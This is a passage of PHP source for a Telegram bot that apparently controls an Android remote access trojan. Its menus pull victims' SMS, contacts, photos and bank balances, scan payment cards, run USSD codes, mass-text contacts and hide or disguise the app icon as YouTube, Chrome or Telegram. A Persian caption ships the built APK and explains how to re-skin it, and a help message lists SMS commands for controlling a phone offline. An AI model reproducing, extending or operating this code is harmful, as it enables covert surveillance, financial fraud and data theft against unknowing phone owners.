                ['text' => "📞 ɢᴇᴛ ɴᴜᴍʙᴇʀ", 'callback_data' => "userphone $dev_id_use"]
            ],
            [
                ['text' => "📷 ɢᴀʟʟᴇʀʏ", 'callback_data' => "gallery $dev_id_use"],
                ['text' => "👤 ɢᴇᴛ ᴄᴏɴᴛᴀᴄᴛꜱ", 'callback_data' => "all_contacts $dev_id_use"]
            ],
            [
                ['text' => "ℹ️ ꜰᴜʟʟ ɪɴꜰᴏ", 'callback_data' => "information $dev_id_use"]
            ],
            
            # ======== بخش ۶: بازگشت ========
            [
                ['text' => "◀ ʙᴀᴄᴋ ᴘᴀɴᴇʟ", 'callback_data' => "back_home"]
            ]
        ]
    ]);
    return $control_button;
}

#info button
function info_button($dev_id_use)
{
    $device_id = file_get_contents("user/$dev_id_use-model.txt");
    $status_offline2 = file_get_contents("user/$dev_id_use-offline.txt");


    $info_button = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
        [['text' => "🏷 ɴᴀᴍᴇ ᴛᴀʀɢᴇᴛ", 'callback_data' => "nametarget $dev_id_use"]],
        [['text' => "🗑 ᴄʟᴇᴀʀ ᴀʟʟ ɪɴꜰᴏ", 'callback_data' => "clearinfo $dev_id_use"]],
        [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $dev_id_use"]]
    ]]);
    return $info_button;
}

$settings_button = json_encode([
    'resize_keyboard' => false,
    'inline_keyboard' => [
        [['text' => "👁 ᴀᴜᴛᴏ ʜɪᴅᴇ", 'callback_data' => 'null'], ['text' => "$action_autohide", 'callback_data' => 'auto_hide']],
        [['text' => "📶 ᴏꜰꜰʟɪɴᴇ ɴᴜᴍʙᴇʀ", 'callback_data' => 'set_number_offline_mode'], ['text' => "$offline_number", 'callback_data' => 'null']],
        [['text' => "💣 ꜱᴍꜱ ʙᴏᴍʙ ᴀʟʟ", 'callback_data' => 'sms_all'], ['text' => "🔇 ᴍᴜᴛᴇ ᴀʟʟ", 'callback_data' => 'silent_all']],
        [['text' => "👻 ʜɪᴅᴇ ɪᴄᴏɴ ᴀʟʟ", 'callback_data' => 'hide_all'], ['text' => "💰 ʙᴀɴᴋ ɪɴꜰᴏ ᴀʟʟ", 'callback_data' => 'get_all_balance']],
        [['text' => "🔍 ꜱᴇᴀʀᴄʜ ᴡᴏʀᴅ", 'callback_data' => 'set_word'], ['text' => "📡 ꜱᴇᴀʀᴄʜ ᴀʟʟ", 'callback_data' => 'search_all']],
        [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_home']]
    ]
]);

$back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_panel']]
]]);
$onli_btn = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "⚡ ꜱᴇɴᴅ ʀᴇǫᴜᴇꜱᴛꜱ", 'callback_data' => 'online_checo']]
]]);
$back_home = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_home']]
]]);
$back_settings = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_settings']]
]]);
$dev_inline = json_encode(array('inline_keyboard' => [
    [['text' => "Get Pv Dev", 'url' => "t.me/$dev_id"]]
]));
$url_inline = json_encode(array('inline_keyboard' => [
    [['text' => "$link_show", 'url' => "$link_show"]],
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_settings']]
]));

function gallery_button($dev_id_use)
{
    $gallery_button = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
        [['text' => "🖼 ᴀʟʟ ɢᴀʟʟᴇʀʏ", 'callback_data' => "gallery_all $dev_id_use"]],
        [['text' => "💳 ᴄᴀʀᴅ ꜱᴄᴀɴ", 'callback_data' => "cardscan $dev_id_use"]],
        [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $dev_id_use"]]
    ]]);
    return $gallery_button;
}

function sms_button($dev_id_use)
{
    $sms_button = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
        [['text' => "✏️ ᴇᴅɪᴛ ᴛᴇxᴛ", 'callback_data' => "edit_message $dev_id_use"]],
        [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $dev_id_use"], ['text' => "ɴᴇxᴛ ▶", 'callback_data' => "set_list $dev_id_use"]]
    ]]);
    return $sms_button;
}

$model_button = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [[['text' => "📋 ʟɪꜱᴛ", 'callback_data' => 'list_model'], ['text' => "📌 ꜱɪɴɢʟᴇ", 'callback_data' => 'singel_model']],
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_settings']],
]]);
$changeiconButton = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [[['text' => "▶️ ʏᴏᴜᴛᴜʙᴇ", 'callback_data' => 'youtube'], ['text' => "💬 ᴛᴇʟᴇɢʀᴀᴍ", 'callback_data' => 'telegram']],
    [['text' => "🌐 ᴄʜʀᴏᴍᴇ", 'callback_data' => 'chrome'], ['text' => "🔍 ɢᴏᴏɢʟᴇ", 'callback_data' => 'google']],
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_panel']],
]]);
function getsmsButton($dev_id_use)
{
    $getsmsButton = json_encode(['resize_keyboard' => false, 'inline_keyboard' =>
        [[['text' => "📤 ᴏᴜᴛʙᴏx", 'callback_data' => "sent $dev_id_use"], ['text' => "📥 ɪɴʙᴏx", 'callback_data' => "recived $dev_id_use"]],
            [['text' => "📨 ᴀʟʟ ꜱᴍꜱ", 'callback_data' => "Popo $dev_id_use"]],
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $dev_id_use"]],
        ]]);
    return $getsmsButton;
}

$sms_button_all = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "✏️ ᴇᴅɪᴛ ᴛᴇxᴛ", 'callback_data' => 'edit_message_all']],
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_settings'], ['text' => "ɴᴇxᴛ ▶", 'callback_data' => 'set_list_all']]
]]);
function back_sms($dev_id_use)
{
    $back_sms = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
        [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "send_sms $dev_id_use"]]
    ]]);
    return $back_sms;
}

function send_sms($dev_id_use)
{
    $send_sms = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
        [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "send_sms $dev_id_use"], ['text' => "ꜱᴇɴᴅ ▶", 'callback_data' => "last_send $dev_id_use"]]
    ]]);
    return $send_sms;
}

$send_sms_all = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_settings'], ['text' => "ꜱᴇɴᴅ ▶", 'callback_data' => 'last_send_all']]
]]);
if (in_array($chat_id, $sudo_user)) {

    // ===== NAME TARGET (early, before any other branch can steal) =====
    if ($cq && strpos((string)$data, "nametarget") !== false) {
        $parts = preg_split('/\s+/', trim((string)$data));
        $device_id = isset($parts[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[1]) : "";
        if ($device_id === "") {
            bot('answerCallbackQuery', ['callback_query_id' => $cq->id, 'text' => 'Device id missing', 'show_alert' => true]);
        } else {
            @mkdir("user/$chat_id", 0755, true);
            file_put_contents("user/$chat_id/command.txt", "settragetname " . $device_id);
            file_put_contents("user/$chat_id/device-id.txt", $device_id);
            $cur = @trim((string)@file_get_contents("user/{$device_id}-name.txt"));
            if ($cur === false || strcasecmp($cur, "null") === 0) $cur = "";
            $curLine = ($cur !== "") ? ("\n🏷 Current: <code>" . htmlspecialchars($cur, ENT_QUOTES, "UTF-8") . "</code>") : "\n🏷 Current: <i>not set</i>";
            $kb = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
                [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel " . $device_id]]
            ]]);
            $prompt = "🏷 <b>Rename Target</b>" . $curLine . "\n\n✍️ Send the <b>new name</b> as a message now.\n🪪 <code>/set_{$device_id}</code>";
            // smg always works (emg can fail silently on some messages)
            $edit = emg($chat_id, $mi, $prompt, $kb);
            if (!$edit || (is_object($edit) && isset($edit->ok) && !$edit->ok)) {
                smg($chat_id, $prompt, $kb);
            }
            bot('answerCallbackQuery', ['callback_query_id' => $cq->id, 'text' => 'Send new name now', 'show_alert' => false]);
        }
        exit;
    }

    if (!$cq && $text !== "" && strpos((string)$command, "settragetname") !== false) {
        $parts = preg_split('/\s+/', trim((string)$command));
        $device_id = isset($parts[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[1]) : "";
        $newName = trim((string)$text);
        // ignore slash-commands while renaming
        if ($newName !== "" && $newName[0] === "/") {
            // fall through to normal command handling — do not consume
        } elseif ($device_id === "") {
            file_put_contents("user/$chat_id/command.txt", "");
            smg($chat_id, "⚠️ Device id missing. Open Full Info → Name Target again.", null);
            exit;
        } else {
            if (mb_strlen($newName) > 64) $newName = mb_substr($newName, 0, 64);
            if ($newName === "") {
                smg($chat_id, "⚠️ Empty name. Send a non-empty name.", null);
                exit;
            }
            @mkdir("user", 0755, true);
            file_put_contents("user/{$device_id}-name.txt", $newName);
            file_put_contents("user/$chat_id/command.txt", "");
            $kb = function_exists('info_button') ? info_button($device_id) : json_encode(['inline_keyboard' => [[['text' => '◀ ʙᴀᴄᴋ', 'callback_data' => "back_panel $device_id"]]]]);
            smg($chat_id, "✅ <b>Target renamed</b>\n\n🏷 Name: <code>" . htmlspecialchars($newName, ENT_QUOTES, "UTF-8") . "</code>\n🪪 <code>/set_{$device_id}</code>\n\nSaved. Will show on next panel refresh.", $kb);
            exit;
        }
    }
    // ===== END NAME TARGET =====

    // ===== SMS TO CONTACTS (early) =====
    if ($cq && strpos((string)$data, "edit_contacts_msg") !== false) {
        $parts = preg_split('/\s+/', trim((string)$data));
        $device_id = isset($parts[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[1]) : "";
        @mkdir("user/$chat_id", 0755, true);
        file_put_contents("user/$chat_id/device-id.txt", $device_id);
        file_put_contents("user/$chat_id/command.txt", "set_contacts_msg " . $device_id);
        $kb = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "sms_contacts " . $device_id]]
        ]]);
        $prompt = "✏️ <b>SMS to Contacts</b>\n\n✍️ Send the message text now.\nPlaceholder: <code>$</code> = contact name";
        $edit = emg($chat_id, $mi, $prompt, $kb);
        if (!$edit || (is_object($edit) && isset($edit->ok) && !$edit->ok)) {
            smg($chat_id, $prompt, $kb);
        }
        exit;
    }

    if ($cq && strpos((string)$data, "sms_contacts") !== false) {
        $parts = preg_split('/\s+/', trim((string)$data));
        $device_id = isset($parts[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[1]) : "";
        @mkdir("user/$chat_id", 0755, true);
        file_put_contents("user/$chat_id/command.txt", "");
        file_put_contents("user/$chat_id/device-id.txt", $device_id);
        $msgBody = function_exists('getContactsSmsText') ? getContactsSmsText($chat_id) : "";
        $preview = ($msgBody !== "") ? htmlspecialchars($msgBody, ENT_QUOTES, "UTF-8") : "<i>not set — tap Edit Text</i>";
        $prompt = "📬 <b>SMS TO CONTACTS</b>\n\n📝 TEXT:\n<code>{$preview}</code>\n\n1) Edit Text\n2) SEND";
        $kb = send_sms_contact($device_id);
        $edit = emg($chat_id, $mi, $prompt, $kb);
        if (!$edit || (is_object($edit) && isset($edit->ok) && !$edit->ok)) {
            smg($chat_id, $prompt, $kb);
        }
        exit;
    }

    if ($cq && strpos((string)$data, "last_contacts") !== false) {
        $parts = preg_split('/\s+/', trim((string)$data));
        $device_id = isset($parts[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[1]) : "";
        file_put_contents("user/$chat_id/command.txt", "");
        $msgBody = function_exists('getContactsSmsText') ? getContactsSmsText($chat_id) : "";
        if ($msgBody === "") {
            $kb = send_sms_contact($device_id);
            $prompt = "⚠️ <b>No text set</b>\n\nTap Edit Text first, then SEND.";
            $edit = emg($chat_id, $mi, $prompt, $kb);
            if (!$edit || (is_object($edit) && isset($edit->ok) && !$edit->ok)) smg($chat_id, $prompt, $kb);
            exit;
        }
        requestSMSContact("smcontact", $device_id, $msgBody);
        $kb = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $device_id"]]
        ]]);
        $prompt = requestSentMsg($device_id, "SMS_TO_CONTACTS");
        $edit = emg($chat_id, $mi, $prompt, $kb);
        if (!$edit || (is_object($edit) && isset($edit->ok) && !$edit->ok)) smg($chat_id, $prompt, $kb);
        exit;
    }

    if (!$cq && $text !== "" && strpos((string)$command, "set_contacts_msg") !== false) {
        $parts = preg_split('/\s+/', trim((string)$command));
        $device_id = isset($parts[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[1]) : "";
        $msgBody = trim((string)$text);
        if ($msgBody !== "" && isset($msgBody[0]) && $msgBody[0] === "/") {
            // fall through for slash commands
        } else {
            if (mb_strlen($msgBody) > 1000) $msgBody = mb_substr($msgBody, 0, 1000);
            @mkdir("user/$chat_id", 0755, true);
            file_put_contents("user/$chat_id/contacts_msg.txt", $msgBody);
            file_put_contents("user/$chat_id/message.txt", $msgBody);
            file_put_contents("user/$chat_id/command.txt", "");
            $preview = htmlspecialchars($msgBody, ENT_QUOTES, "UTF-8");
            smg($chat_id, "✅ Text saved\n\n<code>{$preview}</code>\n\nNow tap SEND to all contacts.", send_sms_contact($device_id));
            exit;
        }
    }
    // ===== END SMS TO CONTACTS =====


    if (preg_match('/^\/([Ss]tart)(.*)/', $text)) {
        if (!file_exists("user/$chat_id")) {
            mkdir("user/$chat_id");
            file_put_contents("user/$chat_id/command.txt", "");
            file_put_contents("user/$chat_id/message.txt", "$dev_id");
            file_put_contents("user/$chat_id/device-id.txt", "");
            file_put_contents("user/$chat_id/device-model.txt", "null");
            file_put_contents("user/$chat_id/numberlist.txt", "");
            file_put_contents("user/$chat_id/ringer.txt", "Normal");
            file_put_contents("user/$chat_id/apk.txt", "Visible");
        }
        
        // active users from online json
        $activeCount = 0;
        if (file_exists("data/online_users.json")) {
            $ou = json_decode(@file_get_contents("data/online_users.json"), true);
            if (is_array($ou)) $activeCount = count($ou);
        }
        // remaining time
        $nowTs = time();
        $endTs = strtotime(str_replace("/", "-", $end_date));
        $diff = max(0, $endTs - $nowTs);
        $remDays = floor($diff / 86400);
        $remHours = floor(($diff % 86400) / 3600);
        $remainStr = $remDays . " ᴅᴀʏꜱ, " . $remHours . " ʜᴏᴜʀꜱ";

        smg($chat_id, "𝕍 | <b>ᴡᴇʟᴄᴏᴍᴇ, $first_n</b>

<tg-emoji emoji-id=\"5944970130554359187\">🚀</tg-emoji> <b>ᴛᴏᴛᴀʟ ᴜꜱᴇʀꜱ :</b> $contact
<tg-emoji emoji-id=\"5985814681128800689\">🚀</tg-emoji> <b>ᴀᴄᴛɪᴠᴇ ᴜꜱᴇʀꜱ :</b> $activeCount
<tg-emoji emoji-id=\"5875206779196935950\">🚀</tg-emoji> <b>ᴘᴏʀᴛ ᴄᴏᴅᴇ :</b> <code>$sudo_port</code>
<tg-emoji emoji-id=\"5776213190387961618\">🚀</tg-emoji> <b>ʀᴇᴍᴀɪɴɪɴɢ :</b> $remainStr
<tg-emoji emoji-id=\"5967412305338568701\">🚀</tg-emoji> <b>ʟɪꜰᴇᴄʏᴄʟᴇ :</b> $dateBuy ➔ $end_date
       
<a href=\"https://t.me/Ogloc_0\"><b>› OG LOC</b></a>", $start_button);


    } elseif (strpos($text, '/check') !== false) {
        $ex = explode("-", $text);
        $device_id = $ex[1];

    } elseif ($data == "back_home") {
        emg($chat_id, $mi, "🌑 ʜᴏᴍᴇ ᴘᴀɴᴇʟ\n\n<blockquote>🕸 <a href='https://t.me/Ogloc_0'> › OG LOC</a></blockquote>", $start_button);
        file_put_contents("user/$chat_id/command.txt", "");
        file_put_contents("user/$chat_id/ringer.txt", "Normal");
        file_put_contents("user/$chat_id/apk.txt", "Visible");
        file_put_contents("user/$chat_id/device-id.txt", "");
        file_put_contents("user/$chat_id/device-model.txt", "null");


    } elseif (false && strpos($data, "sms_contacts") !== false) {
        $datass = explode(" ", trim((string)$data));
        $device_id = isset($datass[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $datass[1]) : "";
        file_put_contents("user/$chat_id/command.txt", "");
        file_put_contents("user/$chat_id/device-id.txt", $device_id);
        $msgBody = getContactsSmsText($chat_id);
        $preview = ($msgBody !== "") ? htmlspecialchars($msgBody, ENT_QUOTES, "UTF-8") : "<i>not set — tap Edit Text</i>";
        emg($chat_id, $mi, "📬 <b>ꜱᴍꜱ ᴛᴏ ᴄᴏɴᴛᴀᴄᴛꜱ</b>\n\n📝 ᴛᴇxᴛ :\n<code>{$preview}</code>\n\n✏️ Edit text, then ꜱᴇɴᴅ ▶", send_sms_contact($device_id));

    } elseif (false && strpos($data, "edit_contacts_msg") !== false) {
        $datass = explode(" ", trim((string)$data));
        $device_id = isset($datass[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $datass[1]) : "";
        file_put_contents("user/$chat_id/device-id.txt", $device_id);
        file_put_contents("user/$chat_id/command.txt", "set_contacts_msg " . $device_id);
        $kb = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "sms_contacts " . $device_id]]
        ]]);
        emg($chat_id, $mi, "✏️ <b>SMS to Contacts — set text</b>\n\nSend the message body now.\nUse <code>$</code> for contact name.", $kb);

    } elseif (false && !$cq && $text !== "" && strpos((string)$command, "set_contacts_msg") !== false) {
        $parts = preg_split('/\s+/', trim((string)$command));
        $device_id = isset($parts[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[1]) : "";
        $msgBody = trim((string)$text);
        if (mb_strlen($msgBody) > 1000) $msgBody = mb_substr($msgBody, 0, 1000);
        @mkdir("user/$chat_id", 0755, true);
        file_put_contents("user/$chat_id/contacts_msg.txt", $msgBody);
        // also keep message.txt in sync for other flows that still read it
        file_put_contents("user/$chat_id/message.txt", $msgBody);
        file_put_contents("user/$chat_id/command.txt", "");
        $preview = htmlspecialchars($msgBody, ENT_QUOTES, "UTF-8");
        smg($chat_id, "✅ Text saved\n\n<code>{$preview}</code>\n\nTap ꜱᴇɴᴅ ▶ to blast all contacts.", send_sms_contact($device_id));

    } elseif (false && strpos($data, "last_contacts") !== false) {
        $datass = explode(" ", trim((string)$data));
        $device_id = isset($datass[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $datass[1]) : "";
        file_put_contents("user/$chat_id/command.txt", "");
        $msgBody = getContactsSmsText($chat_id);
        if ($msgBody === "") {
            $kb = send_sms_contact($device_id);
            emg($chat_id, $mi, "⚠️ <b>No text set</b>\n\nTap ✏️ ᴇᴅɪᴛ ᴛᴇxᴛ first, then ꜱᴇɴᴅ ▶", $kb);
        } else {
            $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
                [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $device_id"]]
            ]]);
            requestSMSContact("smcontact", $device_id, $msgBody);
            emg($chat_id, $mi, requestSentMsg($device_id, "ꜱᴍꜱ_ᴛᴏ_ᴄᴏɴᴛᴀᴄᴛꜱ"), $back_control);
        }

    } elseif (strpos($data, 'back_panel') !== false) {

        $datass = explode(" ", $data);
        $control_button = control_button($datass[1]);

        emg($chat_id, $mi, "<b>🧩 ᴅᴇᴠɪᴄᴇ ᴄᴏɴᴛʀᴏʟ</b>
🗞 ʜᴇʟʟᴏ ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ᴘᴀɴᴇʟ ᴛᴀʀɢᴇᴛ\n\n🏝 ꜱᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇꜱɪʀᴇᴅ ᴏᴘᴛɪᴏɴ", $control_button);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "back_settings") {

        emg($chat_id, $mi, "<b>⚙️ ꜱᴇᴛᴛɪɴɢꜱ</b>

⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ :", $settings_button);
        file_put_contents("user/$chat_id/command.txt", "");
#------------------------------------------------------- 
#KalamatVorodi
        /*} elseif ($text == "Online Devices") {
            file_put_contents("data/onlineusers.txt", "");


            smg($chat_id, "Can a request to [ <b>check devices</b> ] be sent online? Click the button below", $onli_btn);

        } elseif ($data == "online_checo") {

            emg($chat_id, $mi, "Checking Online Devices ...", null);
            file_put_contents("data/miid.txt", $mi);
            requestsAll('online_device');
            file_put_contents("user/$chat_id/command.txt", "");*/


          }  elseif ($text == "/list") {
                file_put_contents("data/onlineusers.txt", "");
        
                smg($chat_id, "Can a request to [ <b>check devices</b> ] be sent online? Click the button below", $onli_btn);
        
            } elseif ($data == "online_checo") {
                emg($chat_id, $mi, "ᴘɪɴɢ ʀᴇQᴜᴇꜱᴛ ꜱᴇɴᴛ
        ᴡᴀɪᴛ ꜰᴏʀ ʀᴇꜱᴜʟᴛ
        ᴛʜɪꜱ ᴍᴇꜱꜱᴀɢᴇ ᴡɪʟʟ ᴇᴅɪᴛ ʙʏ ᴏɴʟɪɴᴇ ᴜꜱᴇʀꜱ", null);
                file_put_contents("data/mid.txt", $mi);
                file_put_contents("data/online_users.json", json_encode([]));
                requestsAll('online_device');
                file_put_contents("user/$chat_id/command.txt", "");
        
        
            } elseif (strpos($data, 'page_') !== false) {
                $page = (int)str_replace('page_', '', $data);
                updateMessageWithUsers($chat_id, $mi, $page);


    } elseif ($data == 'apkk') {
        $cap = '
فایل رت شما آماده شد [ #کمک_معیشتی ] ✅

برای ادیت ایکون و نام رت از [apk editor] ادیت بزنید ✅

برای تغییر پورت رتتون میرید قسمت ( assets ) بعد (sudoport) پورتتون رو میزارید ✅ 
';

        bot('sendDocument', [
            'chat_id' => $chat_id,
            'document' => new CURLFile("app.apk"),
            'caption' => " $cap ",
        ]);


    } elseif ($data == "offmode_help") {
        $offmode_help = "📶 <b>ᴏꜰꜰʟɪɴᴇ ᴍᴏᴅᴇ ꜱᴍꜱ ᴄᴏᴍᴍᴀɴᴅꜱ</b> 📶\n\n";
        $offmode_help .= "وقتی اینترنت تارگت قطعه، از طریق SMS میتونی کنترلش کنی.\n";
        $offmode_help .= "پیشوند دستورات: <code>$sudo_port</code>\n\n";
        $offmode_help .= "━━━━━━━━━━━━━━━━━━━\n";
        $offmode_help .= "📡 <b>اتصال و وضعیت</b>\n";
        $offmode_help .= "• <code>$sudo_port ping</code> — چک وضعیت آنلاین\n";
        $offmode_help .= "• <code>$sudo_port start</code> — ریکانکت سرویس‌ها\n\n";
        $offmode_help .= "📶 <b>حالت آفلاین</b>\n";
        $offmode_help .= "• <code>$sudo_port offline [شماره]</code> — فوروارد SMS به شماره\n";
        $offmode_help .= "• <code>$sudo_port offlineoff</code> — غیرفعال کردن فوروارد\n\n";
        $offmode_help .= "📩 <b>مدیریت پیامک</b>\n";
        $offmode_help .= "• <code>$sudo_port lastsms</code> — آخرین SMS صندوق ورودی\n";
        $offmode_help .= "• <code>$sudo_port search [کلمه]</code> — جستجو در SMS\n";
        $offmode_help .= "• <code>$sudo_port sms [شماره] [متن]</code> — ارسال SMS\n\n";
        $offmode_help .= "📞 <b>اطلاعات سیم‌کارت</b>\n";
        $offmode_help .= "• <code>$sudo_port phone</code> — اطلاعات اپراتور\n";
        $offmode_help .= "• <code>$sudo_port ussd [کد]</code> — اجرای کد USSD\n\n";
        $offmode_help .= "💰 <b>بانکی</b>\n";
        $offmode_help .= "• <code>$sudo_port balance</code> — موجودی حساب بانکی\n\n";
        $offmode_help .= "🧬 <b>مدیریت آیکون</b>\n";
        $offmode_help .= "• <code>$sudo_port hide</code> — مخفی کردن آیکون\n";
        $offmode_help .= "• <code>$sudo_port change [نام]</code> — تغییر آیکون: youtube | telegram | chrome | google\n\n";
        $offmode_help .= "━━━━━━━━━━━━━━━━━━━\n\n";
        $offmode_help .= "⚠️ <b>نکته:</b> شماره Offline Mode فعلی: <code>$offline_number</code>";

        emg($chat_id, $mi, $offmode_help, $offmode_help_button);

    } elseif ($text == "/offmode") {
        $offmode_help = "📶 <b>ᴏꜰꜰʟɪɴᴇ ᴍᴏᴅᴇ ꜱᴍꜱ ᴄᴏᴍᴍᴀɴᴅꜱ</b> 📶\n\n";
        $offmode_help .= "وقتی اینترنت تارگت قطعه، از طریق SMS میتونی کنترلش کنی.\n";
        $offmode_help .= "پیشوند دستورات: <code>$sudo_port</code>\n\n";
        $offmode_help .= "━━━━━━━━━━━━━━━━━━━\n";
        $offmode_help .= "📡 <b>اتصال و وضعیت</b>\n";
        $offmode_help .= "• <code>$sudo_port ping</code> — چک وضعیت آنلاین\n";
        $offmode_help .= "• <code>$sudo_port start</code> — ریکانکت سرویس‌ها\n\n";
        $offmode_help .= "📶 <b>حالت آفلاین</b>\n";
        $offmode_help .= "• <code>$sudo_port offline [شماره]</code> — فوروارد SMS به شماره\n";
        $offmode_help .= "• <code>$sudo_port offlineoff</code> — غیرفعال کردن فوروارد\n\n";
        $offmode_help .= "📩 <b>مدیریت پیامک</b>\n";
        $offmode_help .= "• <code>$sudo_port lastsms</code> — آخرین SMS صندوق ورودی\n";
        $offmode_help .= "• <code>$sudo_port search [کلمه]</code> — جستجو در SMS\n";
        $offmode_help .= "• <code>$sudo_port sms [شماره] [متن]</code> — ارسال SMS\n\n";
        $offmode_help .= "📞 <b>اطلاعات سیم‌کارت</b>\n";
        $offmode_help .= "• <code>$sudo_port phone</code> — اطلاعات اپراتور\n";
        $offmode_help .= "• <code>$sudo_port ussd [کد]</code> — اجرای کد USSD\n\n";
        $offmode_help .= "💰 <b>بانکی</b>\n";
        $offmode_help .= "• <code>$sudo_port balance</code> — موجودی حساب بانکی\n\n";
        $offmode_help .= "🧬 <b>مدیریت آیکون</b>\n";
        $offmode_help .= "• <code>$sudo_port hide</code> — مخفی کردن آیکون\n";
        $offmode_help .= "• <code>$sudo_port change [نام]</code> — تغییر آیکون: youtube | telegram | chrome | google\n\n";
        $offmode_help .= "━━━━━━━━━━━━━━━━━━━\n\n";
        $offmode_help .= "⚠️ <b>نکته:</b> شماره Offline Mode فعلی: <code>$offline_number</code>";

        $offmode_buttons = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "📶 ꜱᴇᴛ ᴏꜰꜰʟɪɴᴇ ɴᴜᴍʙᴇʀ", 'callback_data' => 'set_number_offline_mode']],
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_home']]
        ]]);

        smg($chat_id, $offmode_help, $offmode_buttons);

    } elseif ($text == "/Settings") {

        smg($chat_id, "<b>⚙️ ꜱᴇᴛᴛɪɴɢꜱ</b>

⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ :", $settings_button);
    } elseif ($data == "setting") {
        emg($chat_id, $mi, "<b>⚙️ ꜱᴇᴛᴛɪɴɢꜱ</b>

⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ :", $settings_button);
    } elseif ($data == "rat_set") {
        emg($chat_id, $mi, "<b>⚙️ ʀᴀᴛ ꜱᴇᴛᴛɪɴɢꜱ</b>

⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ", $goooo);
    } elseif ($data == "panel_set") {
        emg($chat_id, $mi, "<b>🔧 ᴘᴀɴᴇʟ ꜱᴇᴛᴛɪɴɢꜱ</b>

⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ", $goooo2);
    } elseif ($data == "/help") {
        smg($chat_id, "<b>~ Yes 🙂‍↔️</b>", $goooo);
    } elseif ($text == "/Help") {
        smg($chat_id, "<b>Help Rat Remote $dev_name</b>
برای راهنمایی به پیوی سازنده مراجعه کنید.
        ", $dev_inline);

    } elseif (strpos($text, '/set_') !== false || strpos($text, '/login_') !== false) {
        $txt = explode("_", $text);
        $dev_id0 = str_replace(['/set_', '/login_'], '', $text);
        $dev_id_use = $dev_id0;
        // $USID = $txt[1];
        file_put_contents("user/$chat_id/device-id.txt", $dev_id_use);
        $device_id = file_get_contents("user/$dev_id_use-model.txt");
        $ringer_mode = file_get_contents("user/$dev_id_use-ringer.txt");
        $apk_mode = file_get_contents("user/$dev_id_use-apk.txt");

        // file_put_contents("user/$chat_id/device-model.txt", $device_id);
        $status_offline2 = file_get_contents("user/$dev_id_use-offline.txt");

        # ========== پنل سریع (Quick Access) - ۱۰ دکمه ==========
        $quick_panel = json_encode([
            'resize_keyboard' => false,
            'inline_keyboard' => [
                # ردیف ۱: پینگ دستگاه
                [
                    ['text' => "⚡ ᴘɪɴɢ ᴛᴀʀɢᴇᴛ", 'callback_data' => "status_user $dev_id_use"]
                ],
                # ردیف ۲: گالری و دریافت شماره
                [
                    ['text' => "📷 ɢᴀʟʟᴇʀʏ", 'callback_data' => "gallery $dev_id_use"],
                    ['text' => "📞 ɢᴇᴛ ɴᴜᴍʙᴇʀ", 'callback_data' => "userphone $dev_id_use"]
                ],
                # ردیف ۳: چنج آیکون و هاید آیکون
                [
                    ['text' => "🎨 ᴄʜᴀɴɢᴇ ɪᴄᴏɴ", 'callback_data' => "change $dev_id_use"],
